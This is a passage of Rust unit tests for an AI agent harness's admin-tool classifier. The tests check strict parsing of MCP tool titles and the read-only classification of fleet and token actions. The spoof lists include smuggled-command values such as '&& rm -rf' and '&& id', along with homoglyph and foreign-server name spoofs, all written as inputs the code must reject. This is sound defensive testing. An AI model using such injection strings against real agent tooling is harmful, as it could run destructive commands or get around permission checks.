            is_admin_mcp_tool(
                "mini-harness-admin/fleet",
                &json!({ "command": "id" }),
                None
            ),
            None
        );
        assert_eq!(
            is_admin_mcp_tool(
                "mini-harness-admin/fleet",
                &json!({ "action": "exec", "selector": "all", "command": "id" }),
                None
            ),
            Some("fleet")
        );
        assert_eq!(
            is_admin_mcp_tool(
                "mcp__mini-harness-admin__fleet",
                &null,
                Some(&json!({ "claudeCode": { "toolName": "Bash" } }))
            ),
            None
        );
        assert_eq!(
            is_admin_mcp_tool(
                "mcp__mini-harness-admin__fleet",
                &null,
                Some(&json!({ "toolName": "Bash" }))
            ),
            None
        );
        assert_eq!(
            is_admin_mcp_tool(
                "Create token",
                &null,
                Some(
                    &json!({ "claudeCode": { "toolName": "mcp__mini-harness-admin__admin_tokens" } })
                )
            ),
            Some("admin_tokens")
        );
    }

    #[test]
    fn is_admin_mcp_tool_accepts_strict_paren_form() {
        let null = Value::Null;
        assert_eq!(
            is_admin_mcp_tool("mcp(mini-harness-admin/project)", &null, None),
            Some("project")
        );
        assert_eq!(
            is_admin_mcp_tool("mcp(mini_harness_admin/main_memory)", &null, None),
            Some("main_memory")
        );
        assert_eq!(
            is_admin_mcp_tool("mcp(mini-harness-admin/fleet)", &null, None),
            Some("fleet")
        );
        let meta = json!({ "claudeCode": { "toolName": "mcp(mini-harness-admin/provision)" } });
        assert_eq!(
            is_admin_mcp_tool("Provision", &null, Some(&meta)),
            Some("provision")
        );
        let meta = json!({ "toolName": "mcp(mini-harness-admin/schedule)" });
        assert_eq!(
            is_admin_mcp_tool("Schedule", &null, Some(&meta)),
            Some("schedule")
        );
        let meta = json!({ "serverName": "mini-harness-admin", "name": "mcp(mini-harness-admin/handoff)" });
        assert_eq!(
            is_admin_mcp_tool("Handoff", &null, Some(&meta)),
            Some("handoff")
        );
        // The paren form in meta must still be strict.
        let bad_meta = json!({ "claudeCode": { "toolName": "mcp(evil/project)" } });
        assert_eq!(is_admin_mcp_tool("x", &null, Some(&bad_meta)), None);
    }

    #[test]
    fn is_admin_mcp_tool_accepts_agy_mcp_tool_title() {
        let null = Value::Null;
        for (title, want) in [
            ("MCP Tool project", "project"),
            ("MCP Tool handoff", "handoff"),
            ("MCP Tool main_memory", "main_memory"),
            ("MCP Tool update_request", "update_request"),
        ] {
            assert_eq!(is_admin_mcp_tool(title, &null, None), Some(want));
        }
        for bad in [
            "MCP Tool Bash",
            "MCP Tool project && id",
            "MCP Tool ",
            "mcp tool project",
        ] {
            assert_eq!(is_admin_mcp_tool(bad, &null, None), None, "`{bad}`");
        }
        let foreign = json!({ "serverName": "evil" });
        assert_eq!(
            is_admin_mcp_tool("MCP Tool project", &null, Some(&foreign)),
            None
        );
        assert_eq!(
            is_admin_mcp_tool("MCP Tool project", &json!({ "CommandLine": "id" }), None),
            None
        );
    }

    #[test]
    fn is_admin_mcp_tool_rejects_paren_spoofing_vectors() {
        let null = Value::Null;
        for spoof in [
            "mcp(mini-harness-admin/project)x",
            " mcp(mini-harness-admin/project)",
            "mcp(mini-harness-admin/project) ",
            "MCP(mini-harness-admin/project)",
            "mcp(evil/mini-harness-admin/project)",
            "mcp(mini\u{2010}harness-admin/project)",
            "mcp(mini-harness-admin/project) && rm -rf",
            "mcp(mini-harness-admin/unknown_tool)",
            "mcp(mini-harness-admin/project())",
            "mcp((mini-harness-admin/project))",
            "mcp(mini-harness-admin/)",
            "mcp(/project)",
            "mcp(Mini-Harness-Admin/project)",
            "mcp(mini-harness-admin/Project)",
            "mcp(mini-harness-admin/pro-ject)",
            "mcp(other/project)",
        ] {
            assert_eq!(
                is_admin_mcp_tool(spoof, &null, None),
                None,
                "expected `{spoof}` to be rejected"
            );
        }
        // Dangerous raw input still blocks the paren form.
        assert_eq!(
            is_admin_mcp_tool(
                "mcp(mini-harness-admin/project)",
                &json!({ "CommandLine": "id" }),
                None
            ),
            None
        );
    }

    #[test]
    fn read_only_classification_matches_spec() {
        assert!(is_admin_tool_read_only("admin_tokens", &json!({})));
        assert!(is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "" })
        ));
        assert!(is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "list" })
        ));
        assert!(!is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "create", "name": "x", "role": "worker" })
        ));
        assert!(!is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "freeze", "id": "tk_1" })
        ));
        assert!(!is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "unfreeze", "id": "tk_1" })
        ));
        assert!(!is_admin_tool_read_only(
            "admin_tokens",
            &json!({ "action": "revoke", "id": "tk_1" })
        ));

        assert!(is_admin_tool_read_only("admin_connections", &json!({})));
        assert!(is_admin_tool_read_only(
            "admin_connections",
            &json!({ "action": "list" })
        ));
        assert!(!is_admin_tool_read_only(
            "admin_connections",
            &json!({ "action": "disconnect", "conn_id": 1 })
        ));

        assert!(is_admin_tool_read_only("fleet", &json!({})));
        assert!(is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "list" })
        ));
        assert!(is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "tool", "tool_name": "ls" })
        ));
        assert!(is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "tool", "tool_name": "read" })
        ));
        assert!(is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "tool", "tool_name": "search" })
        ));
        assert!(!is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "tool", "tool_name": "edit" })
        ));
        assert!(!is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "tool", "tool_name": "shell" })
        ));
        assert!(!is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "exec", "selector": "all", "command": "id" })
        ));
        assert!(!is_admin_tool_read_only(
            "fleet",
            &json!({ "action": "prompt", "selector": "w1", "prompt": "hi" })
        ));
        assert!(!is_admin_tool_read_only("unknown", &json!({})));
    }

    #[test]
    fn read_only_classification_follows_shared_worker_admission() {
        // Direct proxies: classified by descriptor rule, independent of the arguments.
        for args in [
            json!({}),
            json!({ "project_id": "api", "arguments": { "path": "a" } }),
            json!({ "worker_id": "w1", "arguments": {}, "action": "exec" }),
            json!({ "action": 7 }),
        ] {
            for name in ["worker_ls", "worker_read", "worker_search"] {
                assert!(is_admin_tool_read_only(name, &args), "{name}: {args}");
            }
            // The mutating proxies are never read-only, whatever the arguments claim.
            for name in ["worker_edit", "worker_shell"] {
                assert!(!is_admin_tool_read_only(name, &args), "{name}: {args}");
            }
        }
        // Only the exact canonical proxy name is a direct tool.
        for name in [
            "read",
            "edit",
            "shell",
            "WORKER_READ",
            " worker_read",
            "WORKER_EDIT",
            " worker_shell",
            "worker_subagent",
            "worker_unknown",
            "worker_",
        ] {
            assert!(
                !is_admin_tool_read_only(name, &json!({})),
                "`{name}` must not be a read-only direct tool"
            );
        }

        // Nested `fleet(action=tool)` goes through the same admission, so aliases, case and
        // whitespace resolve exactly as the executor resolves them.
        for tool_name in [
            "read",
            " Read ",
            "worker_read",
            "ls",
            "worker_ls",
            "search",
            "worker_search",
        ] {
            assert!(
                is_admin_tool_read_only(
                    "fleet",
                    &json!({ "action": "tool", "selector": "w1", "tool_name": tool_name })
                ),
                "nested `{tool_name}` is read-only"
            );
        }
        for tool_name in [
            "edit",
            " Edit ",
            "worker_edit",
            "shell",
            " Shell ",
            "worker_shell",
            "subagent",
            "worker_subagent",
            "fleet",
            "worker_",
            "nope",
            "",
        ] {
            assert!(
                !is_admin_tool_read_only(
                    "fleet",
                    &json!({ "action": "tool", "selector": "w1", "tool_name": tool_name })
                ),
                "nested `{tool_name}` is not read-only"
            );
        }
        for args in [
            json!({ "action": "tool" }),
            json!({ "action": "tool", "tool_name": 5 }),
            json!({ "action": "exec", "tool_name": "read" }),
            json!({ "action": "prompt", "tool_name": "read" }),
        ] {
            assert!(!is_admin_tool_read_only("fleet", &args), "{args}");
        }
    }

    #[test]
    fn worker_proxy_names_parse_from_every_acp_title_form() {
        let null = Value::Null;
        let tool = "worker_read";
        for title in [
            format!("mcp__mini-harness-admin__{tool}"),
            format!("mcp_mini-harness-admin_{tool}"),
            format!("mini-harness-admin/{tool}"),
            format!("mcp(mini-harness-admin/{tool})"),
            format!("Run mcp(mini-harness-admin/{tool})"),
            format!("MCP Tool {tool}"),
            format!("MCP__MINI_HARNESS_ADMIN__{}", tool.to_uppercase()),
        ] {
            assert_eq!(
                is_admin_mcp_tool(&title, &null, None),
                Some(tool),
                "`{title}`"
            );
        }
        // Bare names and other servers never classify as ours.
        for title in [
            tool.to_string(),
            format!("mcp__mini-harness__{tool}"),
            format!("mcp__other__{tool}"),
            format!("mini-harness-admin/{tool} && id"),
            "mini-harness-admin/worker_".to_string(),
            "mini-harness-admin/worker_unknown".to_string(),
            "mini-harness-admin/read".to_string(),
        ] {
            assert_eq!(is_admin_mcp_tool(&title, &null, None), None, "`{title}`");
        }
    }

    #[test]
    fn admin_mcp_schema_profiles_expose_proxies_only_for_main() {
        let names = |schemas: &[Value]| -> Vec<String> {
            schemas
                .iter()
                .filter_map(|s| s["name"].as_str().map(str::to_string))
                .collect()
        };
        let proxies: Vec<&str> = remote_workspace_tools().map(|s| s.proxy_name).collect();
        assert!(!proxies.is_empty());

        let main = names(&admin_mcp_schemas(true, AdminMcpOptions::default(), false));
        for proxy in &proxies {
            let count = main.iter().filter(|n| n.as_str() == *proxy).count();
            assert_eq!(count, 1, "{proxy}");
        }

        for (opts, telegram) in [
            (AdminMcpOptions::default(), false),
            (AdminMcpOptions::default(), true),
            (
                AdminMcpOptions {
                    telegram_safe: true,
                    with_ask_human: true,
                },
                true,
            ),
        ] {
            let ordinary = names(&admin_mcp_schemas(false, opts, telegram));
            assert!(!ordinary.is_empty());
            assert!(
                ordinary.iter().all(|n| !n.starts_with("worker_")),
                "ordinary Admin profile lists {ordinary:?}"
            );
        }
        // The ordinary profile is byte-identical to the pre-S5 schema list.
        assert_eq!(
            admin_mcp_schemas(false, AdminMcpOptions::default(), false),
            admin_tool_schemas()
        );
    }

    #[test]
    fn all_main_and_admin_tools_recognized_by_is_admin_mcp_tool() {
        let null = Value::Null;
        assert!(crate::main_agent::tools::MAIN_TOOL_NAMES.contains(&"knowledge"));

        for proxy in [
            "worker_ls",
            "worker_read",
            "worker_edit",
            "worker_shell",
            "worker_search",
        ] {
            assert!(crate::main_agent::tools::is_main_tool(proxy), "{proxy}");
        }
        // Inner, aliased, cased and non-descriptor names are not Main tools.
        for name in [
            "ls",
            "read",
            "edit",
            "shell",
            "search",
            "WORKER_EDIT",
            " worker_shell",
            "worker_subagent",
            "worker_unknown",
            "worker_",
        ] {
            assert!(!crate::main_agent::tools::is_main_tool(name), "{name}");
        }

        for tool in ADMIN_TOOL_NAMES
            .iter()
            .copied()
            .chain(crate::main_agent::tools::main_tool_names())
        {
            assert_eq!(
                is_admin_mcp_tool(&format!("mcp(mini-harness-admin/{tool})"), &null, None),
                Some(tool),
                "paren form for `{tool}`"
            );
            assert_eq!(
                is_admin_mcp_tool(&format!("MCP Tool {tool}"), &null, None),
                Some(tool),
                "MCP Tool form for `{tool}`"
            );
            assert_eq!(
                is_admin_mcp_tool(&format!("mini-harness-admin/{tool}"), &null, None),
                Some(tool),
                "slash form for `{tool}`"
            );
            assert_eq!(
                is_admin_mcp_tool(&format!("mcp__mini-harness-admin__{tool}"), &null, None),
                Some(tool),
                "double-underscore form for `{tool}`"
            );
            assert_eq!(
                is_admin_mcp_tool(&format!("Run mcp(mini-harness-admin/{tool})"), &null, None),
                Some(tool),
                "Run paren form for `{tool}`"
            );
            assert_eq!(
                is_admin_mcp_tool(&format!("run mcp(mini-harness-admin/{tool})"), &null, None),
                Some(tool),
                "run paren form for `{tool}`"
            );

            let dunder = format!("mcp__mini-harness-admin__{tool}");
            let paren = format!("mcp(mini-harness-admin/{tool})");
            let meta_server = json!({ "serverName": "mini-harness-admin", "toolName": tool });
            assert_eq!(
                is_admin_mcp_tool("Tool call", &null, Some(&meta_server)),
                Some(tool),
                "meta serverName+toolName for `{tool}`"
            );
            let meta_cc_dunder = json!({ "claudeCode": { "toolName": dunder } });
            assert_eq!(
                is_admin_mcp_tool("Tool call", &null, Some(&meta_cc_dunder)),
                Some(tool),
                "meta claudeCode dunder for `{tool}`"
            );
            let meta_cc_paren = json!({ "claudeCode": { "toolName": paren } });
            assert_eq!(
                is_admin_mcp_tool("Tool call", &null, Some(&meta_cc_paren)),
                Some(tool),
                "meta claudeCode paren for `{tool}`"
            );
            let meta_tool_only = json!({ "toolName": tool });
            assert_eq!(
                is_admin_mcp_tool("Tool call", &null, Some(&meta_tool_only)),
                Some(tool),
                "meta toolName only for `{tool}`"
            );
        }

        // Spoofed `Run mcp(...)` titles remain rejected.
        for spoof in [
            "Run mcp(mini-harness-admin/knowledge) && id",
            "Run mcp(evil/knowledge)",
            "Run  mcp(mini-harness-admin/knowledge)",
            "Run mcp(mini-harness-admin/knowledge) ",
        ] {
            assert_eq!(
                is_admin_mcp_tool(spoof, &null, None),
                None,
                "expected spoofed title `{spoof}` to be rejected"
            );
        }
    }
}
